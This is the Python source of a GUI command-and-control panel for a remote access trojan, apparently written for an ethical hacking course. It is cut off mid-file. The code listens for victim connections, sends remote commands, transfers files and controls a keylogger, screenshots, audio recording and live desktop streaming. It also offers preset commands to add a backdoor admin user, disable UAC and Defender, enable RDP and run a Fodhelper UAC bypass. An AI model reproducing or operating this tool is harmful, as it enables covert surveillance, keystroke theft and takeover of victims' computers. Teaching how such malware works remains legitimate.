################################################
# Author: Watthanasak Jeamwatthanachai, PhD    #
# Class: SIIT Ethical Hacking, 2023-2024       #
################################################

# Import necessary libraries
import socket  # This library is used for creating socket connections.
import json  # JSON is used for encoding and decoding data in a structured format.
import os  # This library allows interaction with the operating system.
import base64
import tkinter as tk
from tkinter import scrolledtext, simpledialog, Listbox, Frame, Label, ttk, messagebox
import threading
import queue
import cv2
import numpy as np
import struct
import platform
from datetime import datetime

# ---vvv--- CONFIGURE STATIC IP ---vvv---
# This should be the static IP address of your cloud VM.
STATIC_IP = '34.81.223.185'
# ---^^^-----------------------------^^^---

# Linux-specific OpenCV initialization
if platform.system() == "Linux":
    # Ensure X11 display is available
    if 'DISPLAY' not in os.environ:
        os.environ['DISPLAY'] = ':0'
    
    # Try to force OpenCV to use X11
    try:
        # Set OpenCV backend to Qt or GTK if available
        cv2.setUseOptimized(True)
    except:
        pass


class MultiClientServerGUI:
    def __init__(self, master):
        self.master = master
        master.title("🛡️ C2 Control Panel - Elite Edition")
        master.geometry("1400x800")
        master.minsize(1200, 700)

        # --- Modern UI Configuration ---
        self.colors = {
            "bg_primary": "#0F1419",      # Deep dark background
            "bg_secondary": "#1A1F29",    # Secondary background
            "bg_tertiary": "#252D3A",     # Tertiary background
            "accent_primary": "#00D4FF",  # Cyan accent
            "accent_secondary": "#FF006E", # Pink accent
            "accent_success": "#00FF88",  # Green success
            "accent_warning": "#FFB700",  # Orange warning
            "accent_danger": "#FF3366",   # Red danger
            "text_primary": "#FFFFFF",    # Primary text
            "text_secondary": "#A0A8B8",  # Secondary text
            "text_dim": "#6B7280",        # Dimmed text
            "border": "#2D3748",          # Border color
            "hover": "#374151"            # Hover color
        }
        
        self.fonts = {
            "title": ("SF Pro Display", 24, "bold"),
            "heading": ("SF Pro Display", 14, "bold"),
            "subheading": ("SF Pro Display", 12, "bold"),
            "body": ("SF Pro Text", 11),
            "mono": ("SF Mono", 10),
            "button": ("SF Pro Text", 11, "bold"),
            "status": ("SF Pro Text", 10)
        }
        
        master.configure(bg=self.colors["bg_primary"])

        # --- Data Structures ---
        self.all_clients = {}
        self.current_target = None
        self.current_client_id = None
        self.screenshot_count = 1
        self.audio_count = 1
        self.log_queue = queue.Queue()
        self.video_queue = queue.Queue()
        self.stream_active = False
        self.stream_busy = False
        self.stream_token = None

        # --- Create Main Layout ---
        self.create_header()
        self.create_main_content()
        self.create_status_bar()

        # --- Start Server ---
        self.log_message("🚀 Initializing C2 Server...", "info")
        self.master.after(100, self.process_log_queue)
        server_thread = threading.Thread(target=self.start_server, daemon=True)
        server_thread.start()

    def create_header(self):
        """Create the header section with title and stats"""
        header_frame = Frame(self.master, bg=self.colors["bg_secondary"], height=80)
        header_frame.pack(fill='x', padx=0, pady=0)
        header_frame.pack_propagate(False)

        # Title section
        title_frame = Frame(header_frame, bg=self.colors["bg_secondary"])
        title_frame.pack(side='left', padx=30, pady=15)
        
        title_label = Label(title_frame, text="C2 CONTROL PANEL", 
                           font=self.fonts["title"], 
                           bg=self.colors["bg_secondary"], 
                           fg=self.colors["accent_primary"])
        title_label.pack(anchor='w')
        
        subtitle_label = Label(title_frame, text="Advanced Remote Administration Tool", 
                             font=self.fonts["body"], 
                             bg=self.colors["bg_secondary"], 
                             fg=self.colors["text_secondary"])
        subtitle_label.pack(anchor='w')

        # Stats section
        stats_frame = Frame(header_frame, bg=self.colors["bg_secondary"])
        stats_frame.pack(side='right', padx=30, pady=20)
        
        self.active_connections_label = Label(stats_frame, 
                                            text="🟢 Active: 0", 
                                            font=self.fonts["subheading"],
                                            bg=self.colors["bg_secondary"], 
                                            fg=self.colors["accent_success"])
        self.active_connections_label.pack(side='left', padx=15)
        
        self.total_connections_label = Label(stats_frame, 
                                           text="📊 Total: 0", 
                                           font=self.fonts["subheading"],
                                           bg=self.colors["bg_secondary"], 
                                           fg=self.colors["text_secondary"])
        self.total_connections_label.pack(side='left', padx=15)

    def create_main_content(self):
        """Create the main content area"""
        main_container = Frame(self.master, bg=self.colors["bg_primary"])
        main_container.pack(fill='both', expand=True, padx=20, pady=(10, 20))

        # Create paned window for resizable sections
        paned_window = ttk.PanedWindow(main_container, orient='horizontal')
        paned_window.pack(fill='both', expand=True)

        # Left panel - Targets
        left_panel = self.create_targets_panel(main_container)
        paned_window.add(left_panel, weight=1)

        # Middle panel - Control & Log
        middle_panel = self.create_control_panel(main_container)
        paned_window.add(middle_panel, weight=3)

        # Right panel - Quick Actions
        right_panel = self.create_actions_panel(main_container)
        paned_window.add(right_panel, weight=1)

    def create_targets_panel(self, parent):
        """Create the targets list panel"""
        panel = Frame(parent, bg=self.colors["bg_secondary"], relief='flat')
        
        # Header
        header_frame = Frame(panel, bg=self.colors["bg_tertiary"], height=40)
        header_frame.pack(fill='x', padx=1, pady=(1, 0))
        header_frame.pack_propagate(False)
        
        Label(header_frame, text="🎯 TARGETS", font=self.fonts["heading"],
              bg=self.colors["bg_tertiary"], fg=self.colors["text_primary"]).pack(pady=10, padx=15)

        # Targets listbox with custom styling
        list_frame = Frame(panel, bg=self.colors["bg_secondary"])
        list_frame.pack(fill='both', expand=True, padx=1, pady=1)
        
        # Scrollbar
        scrollbar = ttk.Scrollbar(list_frame)
        scrollbar.pack(side='right', fill='y')
        
        self.client_listbox = Listbox(list_frame, 
                                     bg=self.colors["bg_secondary"],
                                     fg=self.colors["text_primary"],
                                     selectbackground=self.colors["accent_primary"],
                                     selectforeground=self.colors["bg_primary"],
                                     font=self.fonts["body"],
                                     borderwidth=0,
                                     highlightthickness=0,
                                     activestyle='none',
                                     yscrollcommand=scrollbar.set)
        self.client_listbox.pack(fill='both', expand=True, padx=10, pady=10)
        self.client_listbox.bind("<<ListboxSelect>>", self.select_target)
        
        scrollbar.config(command=self.client_listbox.yview)

        # Target info panel
        self.target_info_frame = Frame(panel, bg=self.colors["bg_tertiary"], height=120)
        self.target_info_frame.pack(fill='x', padx=1, pady=(0, 1))
        self.target_info_frame.pack_propagate(False)
        
        self.target_info_label = Label(self.target_info_frame, 
                                      text="No target selected",
                                      font=self.fonts["status"],
                                      bg=self.colors["bg_tertiary"],
                                      fg=self.colors["text_dim"],
                                      justify='left')
        self.target_info_label.pack(padx=15, pady=10, anchor='w')

        return panel

    def create_control_panel(self, parent):
        """Create the main control and log panel"""
        panel = Frame(parent, bg=self.colors["bg_secondary"])

        # Create notebook for tabs
        style = ttk.Style()
        style.theme_use('clam')
        style.configure('Dark.TNotebook', background=self.colors["bg_secondary"])
        style.configure('Dark.TNotebook.Tab', 
                       background=self.colors["bg_tertiary"],
                       foreground=self.colors["text_secondary"],
                       padding=[20, 10])
        style.map('Dark.TNotebook.Tab',
                 background=[('selected', self.colors["bg_primary"])],
                 foreground=[('selected', self.colors["text_primary"])])

        notebook = ttk.Notebook(panel, style='Dark.TNotebook')
        notebook.pack(fill='both', expand=True, padx=1, pady=1)

        # Terminal tab
        terminal_frame = Frame(notebook, bg=self.colors["bg_primary"])
        notebook.add(terminal_frame, text='🖥️  Terminal')
        self.create_terminal_tab(terminal_frame)

        # File Manager tab
        file_frame = Frame(notebook, bg=self.colors["bg_primary"])
        notebook.add(file_frame, text='📁  Files')
        self.create_file_tab(file_frame)

        # Privilege Escalation tab
        privesc_frame = Frame(notebook, bg=self.colors["bg_primary"])
        notebook.add(privesc_frame, text='🔓  Privilege Escalation')
        self.create_privesc_tab(privesc_frame)

        # Keylogger tab
        keylog_frame = Frame(notebook, bg=self.colors["bg_primary"])
        notebook.add(keylog_frame, text='⌨️  Keylogger')
        self.create_keylogger_tab(keylog_frame)

        return panel

    def create_terminal_tab(self, parent):
        """Create the terminal/console tab"""
        # Log area
        log_frame = Frame(parent, bg=self.colors["bg_primary"])
        log_frame.pack(fill='both', expand=True, padx=15, pady=15)

        self.log_area = scrolledtext.ScrolledText(log_frame, 
                                                 wrap=tk.WORD, 
                                                 state='disabled',
                                                 bg="#000000",
                                                 fg=self.colors["accent_success"],
                                                 font=self.fonts["mono"],
                                                 borderwidth=0,
                                                 highlightthickness=1,
                                                 highlightbackground=self.colors["border"],
                                                 insertbackground=self.colors["accent_primary"])
        self.log_area.pack(fill='both', expand=True)

        # Command input
        cmd_frame = Frame(parent, bg=self.colors["bg_primary"])
        cmd_frame.pack(fill='x', padx=15, pady=(0, 15))

        self.cmd_entry = tk.Entry(cmd_frame, 
                                 bg=self.colors["bg_tertiary"],
                                 fg=self.colors["text_primary"],
                                 font=self.fonts["mono"],
                                 borderwidth=0,
                                 highlightthickness=1,
                                 highlightbackground=self.colors["border"],
                                 highlightcolor=self.colors["accent_primary"],
                                 insertbackground=self.colors["accent_primary"])
        self.cmd_entry.pack(side='left', fill='x', expand=True, ipady=8)
        self.cmd_entry.bind("<Return>", self.send_command_event)

        send_btn = self.create_styled_button(cmd_frame, "Send", self.send_command_event, 
                                           style="primary", icon="📤")
        send_btn.pack(side='right', padx=(10, 0))

    def create_file_tab(self, parent):
        """Create the file management tab"""
        file_controls = Frame(parent, bg=self.colors["bg_primary"])
        file_controls.pack(fill='both', expand=True, padx=15, pady=15)

        # File operations section
        Label(file_controls, text="📁 File Operations", 
              font=self.fonts["heading"],
              bg=self.colors["bg_primary"],
              fg=self.colors["text_primary"]).pack(anchor='w', pady=(0, 15))

        # Download file
        download_frame = Frame(file_controls, bg=self.colors["bg_tertiary"])
        download_frame.pack(fill='x', pady=5)
        
        Label(download_frame, text="Download from target:", 
              font=self.fonts["body"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_secondary"]).pack(side='left', padx=10)
        
        self.download_entry = tk.Entry(download_frame,
                                      bg=self.colors["bg_secondary"],
                                      fg=self.colors["text_primary"],
                                      font=self.fonts["body"],
                                      borderwidth=0,
                                      highlightthickness=0)
        self.download_entry.pack(side='left', fill='x', expand=True, padx=10, pady=8)
        
        download_btn = self.create_styled_button(download_frame, "Download", 
                                               lambda: self.file_operation('download'),
                                               style="secondary", icon="⬇️")
        download_btn.pack(side='right', padx=10, pady=5)

        # Upload file
        upload_frame = Frame(file_controls, bg=self.colors["bg_tertiary"])
        upload_frame.pack(fill='x', pady=5)
        
        Label(upload_frame, text="Upload to target:", 
              font=self.fonts["body"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_secondary"]).pack(side='left', padx=10)
        
        self.upload_entry = tk.Entry(upload_frame,
                                    bg=self.colors["bg_secondary"],
                                    fg=self.colors["text_primary"],
                                    font=self.fonts["body"],
                                    borderwidth=0,
                                    highlightthickness=0)
        self.upload_entry.pack(side='left', fill='x', expand=True, padx=10, pady=8)
        
        upload_btn = self.create_styled_button(upload_frame, "Upload", 
                                             lambda: self.file_operation('upload'),
                                             style="secondary", icon="⬆️")
        upload_btn.pack(side='right', padx=10, pady=5)

    def create_privesc_tab(self, parent):
        """Create the privilege escalation tab"""
        privesc_frame = Frame(parent, bg=self.colors["bg_primary"])
        privesc_frame.pack(fill='both', expand=True, padx=15, pady=15)

        # Header
        Label(privesc_frame, text="🔓 UAC Bypass - Fodhelper Technique", 
              font=self.fonts["heading"],
              bg=self.colors["bg_primary"],
              fg=self.colors["accent_warning"]).pack(anchor='w', pady=(0, 5))
        
        Label(privesc_frame, text="Works on Windows 10/11 with default UAC settings", 
              font=self.fonts["body"],
              bg=self.colors["bg_primary"],
              fg=self.colors["text_dim"]).pack(anchor='w', pady=(0, 20))

        # Escalate to new shell
        escalate_frame = Frame(privesc_frame, bg=self.colors["bg_tertiary"])
        escalate_frame.pack(fill='x', pady=10)
        
        escalate_info = Frame(escalate_frame, bg=self.colors["bg_tertiary"])
        escalate_info.pack(side='left', fill='x', expand=True, padx=15, pady=15)
        
        Label(escalate_info, text="Spawn Elevated Shell", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_primary"]).pack(anchor='w')
        
        Label(escalate_info, text="Creates a new connection with admin privileges", 
              font=self.fonts["status"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_secondary"]).pack(anchor='w', pady=(5, 0))

        escalate_btn = self.create_styled_button(escalate_frame, "Escalate", 
                                               self.escalate_privileges,
                                               style="warning", icon="🚀")
        escalate_btn.pack(side='right', padx=15, pady=15)

        # Run elevated command
        elevated_cmd_frame = Frame(privesc_frame, bg=self.colors["bg_tertiary"])
        elevated_cmd_frame.pack(fill='x', pady=10)
        
        elevated_info = Frame(elevated_cmd_frame, bg=self.colors["bg_tertiary"])
        elevated_info.pack(fill='x', padx=15, pady=15)
        
        Label(elevated_info, text="Run Elevated Command", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_primary"]).pack(anchor='w')
        
        cmd_input_frame = Frame(elevated_info, bg=self.colors["bg_tertiary"])
        cmd_input_frame.pack(fill='x', pady=(10, 0))
        
        self.elevated_cmd_entry = tk.Entry(cmd_input_frame,
                                         bg=self.colors["bg_secondary"],
                                         fg=self.colors["text_primary"],
                                         font=self.fonts["mono"],
                                         borderwidth=0,
                                         highlightthickness=0)
        self.elevated_cmd_entry.pack(side='left', fill='x', expand=True, ipady=5)
        self.elevated_cmd_entry.insert(0, "net user hacker password123 /add")
        
        run_elevated_btn = self.create_styled_button(cmd_input_frame, "Execute", 
                                                    self.run_elevated_command,
                                                    style="danger", icon="⚡")
        run_elevated_btn.pack(side='right', padx=(10, 0))

        # Common elevated commands
        Label(privesc_frame, text="Common Elevated Commands:", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_primary"],
              fg=self.colors["text_secondary"]).pack(anchor='w', pady=(20, 10))

        commands_frame = Frame(privesc_frame, bg=self.colors["bg_primary"])
        commands_frame.pack(fill='x')

        common_commands = [
            ("Add Admin User", "net user hacker password123 /add && net localgroup administrators hacker /add"),
            ("Disable UAC", "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 0 /f"),
            ("Disable Defender", "powershell -Command Set-MpPreference -DisableRealtimeMonitoring $true"),
            ("Enable RDP", "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f")
        ]

        for cmd_name, cmd_text in common_commands:
            cmd_btn = tk.Button(commands_frame, 
                               text=cmd_name,
                               command=lambda c=cmd_text: self.set_elevated_command(c),
                               font=self.fonts["body"],
                               bg=self.colors["bg_tertiary"],
                               fg=self.colors["text_secondary"],
                               borderwidth=0,
                               padx=15,
                               pady=8,
                               cursor="hand2")
            cmd_btn.pack(side='left', padx=5, pady=5)
            cmd_btn.bind("<Enter>", lambda e, b=cmd_btn: b.config(bg=self.colors["hover"]))
            cmd_btn.bind("<Leave>", lambda e, b=cmd_btn: b.config(bg=self.colors["bg_tertiary"]))

    def create_keylogger_tab(self, parent):
        """Create the keylogger management tab"""
        keylog_frame = Frame(parent, bg=self.colors["bg_primary"])
        keylog_frame.pack(fill='both', expand=True, padx=15, pady=15)

        # Header
        Label(keylog_frame, text="⌨️ Keylogger Control Panel", 
              font=self.fonts["heading"],
              bg=self.colors["bg_primary"],
              fg=self.colors["accent_primary"]).pack(anchor='w', pady=(0, 5))
        
        Label(keylog_frame, text="Capture and monitor target's keystrokes in real-time", 
              font=self.fonts["body"],
              bg=self.colors["bg_primary"],
              fg=self.colors["text_dim"]).pack(anchor='w', pady=(0, 20))

        # Control buttons
        control_frame = Frame(keylog_frame, bg=self.colors["bg_tertiary"])
        control_frame.pack(fill='x', pady=10)
        
        control_info = Frame(control_frame, bg=self.colors["bg_tertiary"])
        control_info.pack(side='left', fill='x', expand=True, padx=15, pady=15)
        
        Label(control_info, text="Keylogger Control", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_primary"]).pack(anchor='w')
        
        Label(control_info, text="Start, stop, and monitor keystroke capture", 
              font=self.fonts["status"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_secondary"]).pack(anchor='w', pady=(5, 0))

        # Control buttons frame
        buttons_frame = Frame(control_frame, bg=self.colors["bg_tertiary"])
        buttons_frame.pack(side='right', padx=15, pady=15)

        start_btn = self.create_styled_button(buttons_frame, "Start", 
                                            self.start_keylogger,
                                            style="warning", icon="▶️")
        start_btn.pack(side='left', padx=5)

        stop_btn = self.create_styled_button(buttons_frame, "Stop", 
                                           self.stop_keylogger,
                                           style="danger", icon="⏹️")
        stop_btn.pack(side='left', padx=5)

        status_btn = self.create_styled_button(buttons_frame, "Status", 
                                             self.keylog_status,
                                             style="secondary", icon="📊")
        status_btn.pack(side='left', padx=5)

        # Log retrieval
        logs_frame = Frame(keylog_frame, bg=self.colors["bg_tertiary"])
        logs_frame.pack(fill='x', pady=10)
        
        logs_info = Frame(logs_frame, bg=self.colors["bg_tertiary"])
        logs_info.pack(side='left', fill='x', expand=True, padx=15, pady=15)
        
        Label(logs_info, text="Log Retrieval", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_primary"]).pack(anchor='w')
        
        Label(logs_info, text="Retrieve captured keystrokes from target", 
              font=self.fonts["status"],
              bg=self.colors["bg_tertiary"],
              fg=self.colors["text_secondary"]).pack(anchor='w', pady=(5, 0))

        get_logs_btn = self.create_styled_button(logs_frame, "Get Logs", 
                                               self.get_keylog,
                                               style="primary", icon="📄")
        get_logs_btn.pack(side='right', padx=15, pady=15)

        # Information section
        info_frame = Frame(keylog_frame, bg=self.colors["bg_primary"])
        info_frame.pack(fill='both', expand=True, pady=(20, 0))

        Label(info_frame, text="ℹ️ Keylogger Information", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_primary"],
              fg=self.colors["text_secondary"]).pack(anchor='w', pady=(0, 10))

        info_text = ("• Captures all keyboard input from the target machine\n"
                    "• Records special keys like [ENTER], [BACKSPACE], [CTRL], etc.\n"
                    "• Automatically manages buffer size to prevent memory issues\n"
                    "• Works silently in the background\n"
                    "• Compatible with Windows, macOS, and Linux targets\n"
                    "• Use responsibly and only on systems you own or have permission to test")

        info_label = Label(info_frame, 
                          text=info_text,
                          font=self.fonts["status"],
                          bg=self.colors["bg_primary"],
                          fg=self.colors["text_dim"],
                          justify='left',
                          wraplength=800)
        info_label.pack(anchor='w', padx=20, pady=10)

    def create_actions_panel(self, parent):
        """Create the quick actions panel"""
        panel = Frame(parent, bg=self.colors["bg_secondary"])

        # Header
        header_frame = Frame(panel, bg=self.colors["bg_tertiary"], height=40)
        header_frame.pack(fill='x', padx=1, pady=(1, 0))
        header_frame.pack_propagate(False)
        
        Label(header_frame, text="⚡ QUICK ACTIONS", font=self.fonts["heading"],
              bg=self.colors["bg_tertiary"], fg=self.colors["text_primary"]).pack(pady=10)

        # Actions container
        actions_frame = Frame(panel, bg=self.colors["bg_secondary"])
        actions_frame.pack(fill='both', expand=True, padx=15, pady=15)

        # Session capture section
        Label(actions_frame, text="📸 Session Capture", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_secondary"],
              fg=self.colors["text_secondary"]).pack(anchor='w', pady=(0, 10))

        capture_frame = Frame(actions_frame, bg=self.colors["bg_secondary"])
        capture_frame.pack(fill='x', pady=(0, 20))

        screenshot_btn = self.create_styled_button(capture_frame, "Screenshot", 
                                                 self.screenshot, style="primary", 
                                                 icon="📷", width=15)
        screenshot_btn.pack(fill='x', pady=3)

        audio_btn = self.create_styled_button(capture_frame, "Record Audio", 
                                            self.record_audio, style="primary", 
                                            icon="🎙️", width=15)
        audio_btn.pack(fill='x', pady=3)

        self.stream_button = self.create_styled_button(capture_frame, "Live Desktop", 
                                                      self.toggle_stream, style="success", 
                                                      icon="🖥️", width=15)
        self.stream_button.pack(fill='x', pady=3)

        # System info section
        Label(actions_frame, text="ℹ️ System Info", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_secondary"],
              fg=self.colors["text_secondary"]).pack(anchor='w', pady=(20, 10))

        info_frame = Frame(actions_frame, bg=self.colors["bg_secondary"])
        info_frame.pack(fill='x')

        sysinfo_btn = self.create_styled_button(info_frame, "System Info", 
                                              lambda: self.send_command("systeminfo", None), 
                                              style="secondary", icon="💻", width=15)
        sysinfo_btn.pack(fill='x', pady=3)

        processes_btn = self.create_styled_button(info_frame, "List Processes", 
                                                lambda: self.send_command("tasklist", None), 
                                                style="secondary", icon="📊", width=15)
        processes_btn.pack(fill='x', pady=3)

        network_btn = self.create_styled_button(info_frame, "Network Info", 
                                              lambda: self.send_command("ipconfig", "/all"), 
                                              style="secondary", icon="🌐", width=15)
        network_btn.pack(fill='x', pady=3)

        # Keylogger section
        Label(actions_frame, text="⌨️ Keylogger", 
              font=self.fonts["subheading"],
              bg=self.colors["bg_secondary"],
              fg=self.colors["text_secondary"]).pack(anchor='w', pady=(20, 10))

        keylog_frame = Frame(actions_frame, bg=self.colors["bg_secondary"])
        keylog_frame.pack(fill='x')

        start_keylog_btn = self.create_styled_button(keylog_frame, "Start", 
                                                   self.start_keylogger, 
                                                   style="warning", icon="▶️", width=15)
        start_keylog_btn.pack(fill='x', pady=3)

        stop_keylog_btn = self.create_styled_button(keylog_frame, "Stop", 
                                                  self.stop_keylogger, 
                                                  style="danger", icon="⏹️", width=15)
        stop_keylog_btn.pack(fill='x', pady=3)

        get_keylog_btn = self.create_styled_button(keylog_frame, "Get Logs", 
                                                 self.get_keylog, 
                                                 style="primary", icon="📄", width=15)
        get_keylog_btn.pack(fill='x', pady=3)

        status_keylog_btn = self.create_styled_button(keylog_frame, "Status", 
                                                    self.keylog_status, 
                                                    style="secondary", icon="📊", width=15)
        status_keylog_btn.pack(fill='x', pady=3)

        return panel

    def create_status_bar(self):
        """Create the status bar at the bottom"""
        status_bar = Frame(self.master, bg=self.colors["bg_tertiary"], height=30)
        status_bar.pack(fill='x', side='bottom')
        status_bar.pack_propagate(False)

        # Status text
        self.status_label = Label(status_bar, 
                                text="🟢 Server running on port 5555", 
                                font=self.fonts["status"],
                                bg=self.colors["bg_tertiary"],
                                fg=self.colors["text_secondary"])
        self.status_label.pack(side='left', padx=20, pady=5)

        # Time
        self.time_label = Label(status_bar, 
                              text="",
                              font=self.fonts["status"],
                              bg=self.colors["bg_tertiary"],
                              fg=self.colors["text_dim"])
        self.time_label.pack(side='right', padx=20, pady=5)
        self.update_time()

    def create_styled_button(self, parent, text, command, style="primary", icon="", width=None):
        """Create a styled button with hover effects"""
        colors = {
            "primary": (self.colors["accent_primary"], self.colors["text_primary"]),
            "secondary": (self.colors["bg_tertiary"], self.colors["text_primary"]),
            "success": (self.colors["accent_success"], self.colors["bg_primary"]),
            "warning": (self.colors["accent_warning"], self.colors["bg_primary"]),
            "danger": (self.colors["accent_danger"], self.colors["text_primary"])
        }
        
        bg_color, fg_color = colors.get(style, colors["primary"])
        
        btn_text = f"{icon} {text}" if icon else text
        
        btn = tk.Button(parent, 
                       text=btn_text,
                       command=command,
                       font=self.fonts["button"],
                       bg=bg_color,
                       fg=fg_color,
                       borderwidth=0,
                       padx=20,
                       pady=10,
                       cursor="hand2",
                       width=width)
        
        # Hover effects
        def on_enter(e):
            btn.config(bg=self.adjust_brightness(bg_color, 1.2))
        
        def on_leave(e):
            btn.config(bg=bg_color)
        
        btn.bind("<Enter>", on_enter)
        btn.bind("<Leave>", on_leave)
        
        return btn

    def adjust_brightness(self, hex_color, factor):
        """Adjust the brightness of a hex color"""
        rgb = tuple(int(hex_color[i:i+2], 16) for i in (1, 3, 5))
        new_rgb = tuple(min(255, int(c * factor)) for c in rgb)
        return f"#{new_rgb[0]:02x}{new_rgb[1]:02x}{new_rgb[2]:02x}"

    def update_time(self):
        """Update the time in status bar"""
        current_time = datetime.now().strftime("%H:%M:%S")
        self.time_label.config(text=f"🕐 {current_time}")
        self.master.after(1000, self.update_time)

    def update_connection_stats(self):
        """Update connection statistics in header"""
        active = len(self.all_clients)
        self.active_connections_label.config(text=f"🟢 Active: {active}")
        
        # You could track total connections over time
        total = active  # For now, just show active
        self.total_connections_label.config(text=f"📊 Total: {total}")

    # --- GUI and Queue Management ---
    def process_log_queue(self):
        try:
            while True:
                message = self.log_queue.get_nowait()
                if isinstance(message, tuple):
                    # Handle special commands for GUI updates
                    command, value = message
                    if command == 'add_client':
                        client_id, name = value
                        self.client_listbox.insert(tk.END, f"🟢 {name} ({client_id})")
                        self.update_connection_stats()
                    elif command == 'remove_client':
                        client_id_to_remove = value
                        # Find and remove client from listbox
                        for i, item in enumerate(self.client_listbox.get(0, tk.END)):
                            if f"({client_id_to_remove})" in item:
                                self.client_listbox.delete(i)
                                break
                        self.update_connection_stats()
                else:
                    # Check for message type
                    if isinstance(message, dict):
                        msg_type = message.get('type', 'info')
                        msg_text = message.get('text', str(message))
                    else:
                        msg_type = 'info'
                        msg_text = str(message)
                    
                    # Add timestamp
                    timestamp = datetime.now().strftime("%H:%M:%S")
                    formatted_msg = f"[{timestamp}] {msg_text}"
                    
                    self.log_area.configure(state='normal')
                    
                    # Apply color based on message type
                    if msg_type == 'error':
                        self.log_area.insert(tk.END, formatted_msg + '\n', 'error')
                        self.log_area.tag_config('error', foreground=self.colors["accent_danger"])
                    elif msg_type == 'success':
                        self.log_area.insert(tk.END, formatted_msg + '\n', 'success')
                        self.log_area.tag_config('success', foreground=self.colors["accent_success"])
                    elif msg_type == 'warning':
                        self.log_area.insert(tk.END, formatted_msg + '\n', 'warning')
                        self.log_area.tag_config('warning', foreground=self.colors["accent_warning"])
                    else:
                        self.log_area.insert(tk.END, formatted_msg + '\n')
                    
                    self.log_area.configure(state='disabled')
                    self.log_area.see(tk.END)
        except queue.Empty:
            pass
        self.master.after(100, self.process_log_queue)

    def log_message(self, message, msg_type='info'):
        """Enhanced logging with message types"""
        self.log_queue.put({'text': message, 'type': msg_type})

    def select_target(self, event=None):
        selected_indices = self.client_listbox.curselection()
        if not selected_indices:
            return
        
        selected_item = self.client_listbox.get(selected_indices[0])
        # Extract client_id from "🟢 Name (ip:port)"
        client_id = selected_item[selected_item.rfind("(")+1:-1]

        self.current_client_id = client_id
        self.current_target = self.all_clients.get(client_id, {}).get('socket')
        
        if self.current_target:
            client_info = self.all_clients.get(client_id, {})
            info_text = f"Target: {client_info.get('name', 'Unknown')}\n"
            info_text += f"Address: {client_id}\n"
            info_text += f"Status: Connected"
            self.target_info_label.config(text=info_text)
            
            self.master.title(f"🛡️ C2 Panel - Active: {client_info.get('name', client_id)}")
            self.log_message(f"✅ Switched to target: {client_info.get('name', client_id)}", "success")
        else:
            self.target_info_label.config(text="Target disconnected")
            self.log_message(f"❌ Target {client_id} no longer available.", "error")
            self.master.title("🛡️ C2 Control Panel - Elite Edition")
            if self.stream_active:
                self.stop_stream_logic()

    # --- Server and Client Management ---
    def start_server(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            sock.bind(('0.0.0.0', 5555))
            sock.listen(5)
            self.log_message('✅ Server listening on port 5555', 'success')
            self.status_label.config(text="🟢 Server active on port 5555")
            while True:
                target, ip = sock.accept()
                client_id = f"{ip[0]}:{ip[1]}"
                # Schedule the name prompt to run on the main thread
                self.master.after(0, self.prompt_for_client_name, target, client_id)
        except Exception as e:
            self.log_message(f"❌ Server startup error: {e}", 'error')
            self.status_label.config(text="🔴 Server error", fg=self.colors["accent_danger"])

    def prompt_for_client_name(self, target, client_id):
        name = simpledialog.askstring("New Target Connected", 
                                     f"Enter a nickname for {client_id}:", 
                                     parent=self.master)
        if not name:
            name = f"Target_{len(self.all_clients) + 1}"
        
        self.all_clients[client_id] = {'socket': target, 'name': name}
        self.log_message(f'🎯 New target connected: "{name}" ({client_id})', 'success')
        self.log_queue.put(('add_client', (client_id, name)))

    def remove_client(self, client_id):
        if client_id in self.all_clients:
            client_info = self.all_clients.pop(client_id, None)
            if client_info:
                client_info['socket'].close()
            
            if self.current_client_id == client_id:
                self.current_target = None
                self.current_client_id = None
                self.master.title("🛡️ C2 Control Panel - Elite Edition")
                self.target_info_label.config(text="No target selected")
            
            self.log_queue.put(('remove_client', client_id))
            self.log_message(f"❌ Target {client_info.get('name', client_id)} disconnected.", 'warning')

    # --- Additional GUI Methods ---
    def set_elevated_command(self, command):
        """Set command in the elevated command entry"""
        self.elevated_cmd_entry.delete(0, tk.END)
        self.elevated_cmd_entry.insert(0, command)

    def escalate_privileges(self):
        """Handle privilege escalation button click"""
        if not self.current_target:
            messagebox.showwarning("No Target", "Please select a target first.")
            return
        
        # Ask for custom host:port or use default
        result = messagebox.askyesnocancel("Privilege Escalation", 
                                          "Use current connection details for elevated shell?\n\n"
                                          "Yes: Use current connection\n"
                                          "No: Specify custom host:port\n"
                                          "Cancel: Abort operation")
        
        if result is None:  # Cancel
            return
        elif result:  # Yes - use current
            self.send_command("escalate", None)
        else:  # No - ask for custom
            custom = simpledialog.askstring("Custom Connection", 
                                          "Enter host:port for elevated shell\n"
                                          "(e.g., 192.168.1.100:6666):",
                                          parent=self.master)
            if custom:
                self.send_command("escalate", custom)

    def run_elevated_command(self):
        """Execute command with elevated privileges"""
        if not self.current_target:
            messagebox.showwarning("No Target", "Please select a target first.")
            return
        
        command = self.elevated_cmd_entry.get().strip()
        if command:
            self.send_command("run_elevated", command)
            self.log_message(f"⚡ Executing elevated command: {command}", "warning")

    def file_operation(self, operation):
        """Handle file download/upload operations"""
        if not self.current_target:
            messagebox.showwarning("No Target", "Please select a target first.")
            return
        
        if operation == 'download':
            file_path = self.download_entry.get().strip()
            if file_path:
                self.send_command("download", file_path)
                self.log_message(f"⬇️ Downloading: {file_path}", "info")
        elif operation == 'upload':
            file_path = self.upload_entry.get().strip()
            if file_path:
                self.send_command("upload", file_path)
                self.log_message(f"⬆️ Uploading: {file_path}", "info")

    def screenshot(self):
        self.send_command("screenshot")
